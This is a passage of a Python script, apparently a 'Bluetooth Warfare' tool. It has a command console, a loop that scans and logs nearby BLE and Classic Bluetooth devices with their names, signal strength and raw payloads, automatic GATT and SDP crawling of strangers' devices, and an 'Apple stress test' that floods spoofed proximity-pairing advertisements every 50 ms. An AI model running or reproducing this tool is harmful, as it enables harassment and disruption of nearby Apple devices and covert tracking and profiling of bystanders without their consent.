    logging.info("[!!!] ENGAGING APPLE STRESS TEST...")
    set_radio_owner("stress")
    device = None
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        periph = Peripheral(device)
        while stress_active:
            for p in APPLE_PAYLOADS:
                if not stress_active: break
                try:
                    adv_data = AdvDataFieldList()
                    adv_data.add(AdvManufacturerSpecificData(p))
                    periph.set_adv_data(adv_data)
                    periph.start_advertising()
                    time.sleep(0.05)
                    periph.stop_advertising()
                except Exception as e:
                    logging.debug(f"Stress cycle error: {e}")
    except Exception as e:
        logging.error(f"Stress test failed: {e}")
    finally:
        if device: device.close()
        set_radio_owner("mission")
        logging.info("[*] Stress test stopped.")

def handle_commands(base_path, db_path):
    global stress_active
    print("\n--- Bluetooth Warfare C2 Console ---")
    print("Type 'help' for a list of commands.")
    
    while mission_active:
        if select.select([sys.stdin], [], [], 1)[0]:
            cmd = sys.stdin.readline().strip().lower()
            if not cmd: continue
            
            if cmd == "help":
                print("\nAvailable Commands:")
                print("  status  - Show current mission status and stats")
                print("  list    - List top 20 discovered devices by RSSI")
                print("  stress  - Start Apple proximity pairing stress test")
                print("  stop    - Stop the stress test")
                print("  reset   - Reset the Bluetooth adapters")
                print("  exit    - Terminate the mission and exit")
            elif cmd == "exit":
                logging.info("[*] Exit command received.")
                request_shutdown("command")
                os.kill(os.getpid(), signal.SIGTERM)
            elif cmd == "status":
                with inventory_lock:
                    active_cnt = len([d for d in device_inventory.values() if d.avg_rssi > -80])
                    print(f"\n[STATUS] Total Devices: {len(device_inventory)} | Active (>-80dBm): {active_cnt}")
                
                with Database(db_path) as c:
                    c.execute("SELECT COUNT(*) FROM devices")
                    ble_cnt = c.fetchone()[0]
                    c.execute("SELECT COUNT(*) FROM device_events")
                    ble_events = c.fetchone()[0]
                    c.execute("SELECT COUNT(*) FROM classic_devices")
                    cl_cnt = c.fetchone()[0]
                    c.execute("SELECT COUNT(*) FROM classic_device_events")
                    cl_events = c.fetchone()[0]
                    c.execute("SELECT COUNT(*) FROM gatt_characteristics")
                    gatt_chars = c.fetchone()[0]
                
                # Disk usage
                try:
                    usage = shutil.disk_usage(base_path)
                    free_gb = usage.free / (1024**3)
                    print(f"[DISK] Path: {base_path} | Free: {free_gb:.1f} GB")
                except: pass
                
                print(f"[DB] BLE: {ble_cnt} | Classic: {cl_cnt}")
                print(f"[DB] BLE Events: {ble_events} | Classic Events: {cl_events} | GATT Chars: {gatt_chars}")
                print(f"[RADIO] Owner: {get_radio_owner()} | Subprocesses: {sum(1 for p in subprocesses if p.poll() is None)}")
                print(f"[STRESS] Active: {stress_active}")
            elif cmd == "list":
                with inventory_lock:
                    print(f"\n[INVENTORY] Top 20 Devices (by RSSI):")
                    sorted_devices = sorted(device_inventory.values(), key=lambda x: x.avg_rssi, reverse=True)
                    for d in sorted_devices[:20]:
                        vendor = get_oui_vendor(d.mac)
                        display_name = f" | {d.name}" if getattr(d, "name", None) else ""
                        print(f"  {d.mac} | {d.avg_rssi:5.1f} dBm | {vendor:8} | Crawled: {d.crawled}{display_name}")
            elif cmd == "stress":
                if not stress_active:
                    stress_active = True
                    threading.Thread(target=stress_test_worker, daemon=True).start()
                else:
                    print("Stress test already running.")
            elif cmd == "stop":
                stress_active = False
                print("Stopping stress test...")
            elif cmd == "reset":
                reset_radio(CONFIG["whad_interface"])
                reset_radio(CONFIG["hci_adapter"])
            else:
                print(f"Unknown command: {cmd}. Type 'help' for assistance.")

def reset_radio(adapter):
    """Attempt to reset a hung Bluetooth radio and enable discovery."""
    try:
        if adapter == CONFIG["whad_interface"]:
            logging.info(f"[*] Resetting WHAD adapter ({adapter})...")
            subprocess.run(["whadup", adapter], check=False)
        else:
            logging.info(f"[*] Resetting radio {adapter} and setting piscan...")
            subprocess.run(["sudo", "hciconfig", adapter, "reset"], check=False)
            subprocess.run(["sudo", "hciconfig", adapter, "piscan"], check=False)
    except Exception as e:
        logging.error(f"[!] Radio reset failed for {adapter}: {e}")

def request_shutdown(reason=None):
    global mission_active, stress_active
    mission_active = False
    stress_active = False
    radio_free.set()
    if reason:
        logging.info(f"[*] Shutdown requested ({reason}).")
    else:
        logging.info("[*] Shutdown requested.")

def watchdog_check(base_path):
    """
    Check if background processes are alive; restart if dead.
    Tracks and restarts critical monitors (btmon, ubertooth-btle).
    """
    global subprocesses
    active_p = []
    for p in subprocesses:
        if p.poll() is not None:
            # Process died
            cmd = p.args
            logging.warning(f"[!] Subprocess died (RC={p.returncode}): {' '.join(cmd)}. Restarting...")
            close_subprocess_handle(p)
            if "btmon" in cmd:
                new_p = run_hci_monitor(base_path)
                if new_p: active_p.append(new_p)
            elif "ubertooth-btle" in cmd:
                new_p = run_ubertooth_sniff(base_path)
                if new_p: active_p.append(new_p)
        else:
            active_p.append(p)
    subprocesses = active_p

def mission_loop(base_path, db_path):
    global mission_active
    logging.info("[*] Entering MISSION LOOP...")
    
    device = None
    try:
        interface = CONFIG["whad_interface"]
        device = WhadDevice.create(interface)
        scanner = Scanner(device)
        enable_active_scan(scanner)
        set_radio_owner("mission")
        
        last_classic_scan = 0
        last_watchdog = 0
        classic_interval = CLASSIC_SCAN_INTERVAL
        watchdog_interval = WATCHDOG_INTERVAL
        
        while mission_active:
            # Ensure device and scanner are active
            if device is None or scanner is None:
                try:
                    device = WhadDevice.create(interface)
                    scanner = Scanner(device)
                    enable_active_scan(scanner)
                except Exception as e:
                    logging.error(f"Failed to (re)initialize WHAD device: {e}")
                    time.sleep(5)
                    continue

            # 0. Check for Stress Test Interruption
            if stress_active:
                logging.info("[*] Recon loop yielding radio for Stress Test...")
                try:
                    device.close()
                except: pass
                device = None
                scanner = None
                set_radio_owner("stress")
                radio_free.set()
                while stress_active and mission_active:
                    time.sleep(0.5)
                radio_free.clear()
                set_radio_owner("mission")
                logging.info("[*] Resuming Recon loop...")
                continue # Re-init device at top of loop

            # 1. Process BLE Adverts
            try:
                # Use discover_devices with a timeout to allow other loop tasks to run
                for advert in scanner.discover_devices(timeout=BLE_DISCOVERY_TIMEOUT, updates=True):
                    obs = build_ble_observation(advert)
                    mac = advert.address
                    rssi = advert.rssi
                    seen_at = datetime.now().isoformat()
                    summary_row = None
                    with inventory_lock:
                        if mac not in device_inventory:
                            device_inventory[mac] = DeviceEntry(mac)
                            logging.info(f"[+] New BLE Device: {mac} (RSSI: {rssi})")
                        entry = device_inventory[mac]
                        entry.address_type = getattr(advert, "address_type", entry.address_type)
                        entry.add_rssi(rssi, seen_at=seen_at)
                        entry.name = merge_device_names(entry.name, obs["name"])
                    
                    with Database(db_path) as c:
                        raw_payload = obs["adv_raw"]
                        scan_rsp_payload = obs["rsp_raw"]
                        parsed_payload = obs["adv_meta"]
                        platform = obs["platform"]
                        vendor = get_oui_vendor(mac)
                        metadata = json.dumps(obs["metadata"])
                        now_iso = seen_at
                        c.execute('''INSERT INTO device_events (mac, seen_at, rssi, name, oui, platform, metadata, raw_payload, scan_rsp_payload, advertisement_metadata, scan_rsp_metadata, source)
                                     VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                                  (mac, now_iso, rssi, obs["advertisement_name"], vendor, platform, metadata, raw_payload, scan_rsp_payload,
                                   json.dumps(obs["adv_meta"]), json.dumps(obs["rsp_meta"]) if scan_rsp_payload else None, "advertisement"))
                        if scan_rsp_payload:
                            c.execute('''INSERT INTO device_events (mac, seen_at, rssi, name, oui, platform, metadata, raw_payload, scan_rsp_payload, advertisement_metadata, scan_rsp_metadata, source)
                                         VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                                      (mac, now_iso, rssi, obs["scan_response_name"] or obs["advertisement_name"], vendor, platform, metadata,
                                       scan_rsp_payload, None, json.dumps(obs["adv_meta"]), json.dumps(obs["rsp_meta"]), "scan_response"))
                        summary_row = (mac, now_iso, now_iso, obs["name"] or obs["advertisement_name"], vendor, entry.avg_rssi, platform, metadata, raw_payload, scan_rsp_payload,
                                       json.dumps(obs["adv_meta"]), json.dumps(obs["rsp_meta"]) if scan_rsp_payload else None,
                                       entry.min_rssi, entry.max_rssi, entry.sample_count, entry.first_seen, entry.last_seen)
                    if summary_row:
                        queue_ble_record(db_path, summary_row)
            except Exception as e:
                logging.error(f"Scanner error: {e}")
                if "timeout" in str(e).lower() or "answer to a command" in str(e).lower():
                    logging.warning("[!] Scanner timeout detected, resetting device...")
                    try: device.close()
                    except: pass
                    device = None
                    scanner = None
                    continue

            # 2. Watchdog
            if time.time() - last_watchdog > watchdog_interval:
                watchdog_check(base_path)
                last_watchdog = time.time()

            # 3. Trigger Classic Scan
            if time.time() - last_classic_scan > classic_interval:
                classic_devs = scan_classic()
                with Database(db_path) as c:
                    for cd in classic_devs:
                        logging.info(f"[+] Classic Device Found: {cd['mac']} ({cd['name']})")
                        sdp_xml = crawl_sdp(cd['mac'])
                        now_iso = datetime.now().isoformat()
                        parsed_info = cd.get("parsed_info") or {}
                        with inventory_lock:
                            entry = device_inventory.get(cd["mac"])
                            if entry:
                                entry.classic_info = parsed_info
                                entry.name = merge_device_names(entry.name, cd.get("name"))
                        c.execute('''INSERT INTO classic_devices (mac, name, class_of_device, sdp_xml, last_seen)
                                     VALUES (?, ?, ?, ?, ?)
                                     ON CONFLICT(mac) DO UPDATE SET 
                                     last_seen=excluded.last_seen,
                                     sdp_xml=excluded.sdp_xml,
                                     name=excluded.name,
                                     class_of_device=COALESCE(excluded.class_of_device, classic_devices.class_of_device)''',
                                  (cd['mac'], cd['name'], parsed_info.get("class_of_device"), sdp_xml, now_iso))
                        c.execute('''INSERT INTO classic_device_events (mac, seen_at, name, class_of_device, paired, trusted, blocked, connected, uuids, info_text, sdp_xml, source)
                                     VALUES (?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?, ?)''',
                                  (cd['mac'], now_iso, cd['name'], parsed_info.get("class_of_device"),
                                   int(parsed_info["paired"]) if parsed_info.get("paired") is not None else None,
                                   int(parsed_info["trusted"]) if parsed_info.get("trusted") is not None else None,
                                   int(parsed_info["blocked"]) if parsed_info.get("blocked") is not None else None,
                                   int(parsed_info["connected"]) if parsed_info.get("connected") is not None else None,
                                   json.dumps(parsed_info.get("uuids", [])),
                                   cd.get("info_text"),
                                   sdp_xml,
                                   "classic_scan"))
                last_classic_scan = time.time()

            with inventory_lock:
                # Prioritize: stable, recently seen, paired/trusted/connected targets first; then strong RSSI and Apple
                now = time.time()
                targets = [
                    d for d in device_inventory.values()
                    if not d.crawled
                    and d.crawl_attempts < GATT_CRAWL_ATTEMPTS
                    and d.avg_rssi > GATT_CRAWL_RSSI_THRESHOLD
                    and d.mac not in BLACKLIST
                    and d.gatt_retry_ready()
                ]
                if targets:
                    target = sorted(targets, key=lambda x: x.gatt_target_score(), reverse=True)[0]
                    
                    target.crawl_attempts += 1
                    try:
                        device.close()
                    except: pass
                    device = None
                    scanner = None
                    time.sleep(2) # Give hardware a breather
                    
                    if crawl_gatt(target.mac, base_path):
                        target.crawled = True
                    # Device will be re-initialized at top of loop
            flush_ble_queue(db_path)
            time.sleep(BLE_IDLE_SLEEP)
    except Exception as e:
        logging.error(f"Mission Loop Error: {e}")
    finally:
        flush_ble_queue(db_path, force=True)
        if device: device.close()

def main():
    parser = argparse.ArgumentParser(description="Bluetooth Warfare Script (WHAD-powered)")
    parser.add_argument("--path", default="/mnt/mypassport/captures/warfare", help="Base path for captures and logs")
    parser.add_argument("--interface", default="uart0", help="WHAD interface (e.g., uart0, /dev/ttyACM0)")
    parser.add_argument("--hci", default="hci0", help="HCI adapter for Classic scans (e.g., hci0)")
    args = parser.parse_args()

    # Set process group so we can kill all children easily
    try:
        os.setpgrp()
    except:
        pass
        
    CONFIG["base_path"] = args.path
    CONFIG["whad_interface"] = args.interface
    CONFIG["hci_adapter"] = args.hci
    
    DB_PATH = os.path.join(CONFIG["base_path"], "warfare.db")
    
    # Ensure capture path is accessible
    if not os.path.exists(CONFIG["base_path"]):
        try:
            os.makedirs(CONFIG["base_path"], exist_ok=True)
        except Exception as e:
            logging.error(f"[!] Cannot create base path {CONFIG['base_path']}: {e}")
            sys.exit(1)
        
    setup_dirs(CONFIG["base_path"])
    
    if not os.access(CONFIG["base_path"], os.W_OK):
        logging.error(f"[!] Cannot write to {CONFIG['base_path']}. Check permissions.")
        sys.exit(1)

    init_db(DB_PATH)
    logging.info(f"[*] Data saving to: {CONFIG['base_path']}")
    logging.info(f"[*] WHAD Interface: {CONFIG['whad_interface']} | HCI Adapter: {CONFIG['hci_adapter']}")
    
    atexit.register(cleanup)
    def handle_shutdown(signum, frame):
        request_shutdown(f"signal {signum}")
        raise SystemExit(0)
    signal.signal(signal.SIGINT, handle_shutdown)
    signal.signal(signal.SIGTERM, handle_shutdown)
    
    # Start background monitors
    run_hci_monitor(CONFIG["base_path"])
    run_ubertooth_sniff(CONFIG["base_path"])
    
    # Start C2 interface in separate thread
    threading.Thread(target=handle_commands, args=(CONFIG["base_path"], DB_PATH), daemon=True).start()
    
    # Start main mission loop
    try:
        mission_loop(CONFIG["base_path"], DB_PATH)
    except KeyboardInterrupt:
        sys.exit(0)
    except Exception as e:
        logging.critical(f"FATAL ERROR: {e}")
    finally:
        cleanup()
        print("\n[*] Mission Terminated.")

if __name__ == "__main__":
    main()
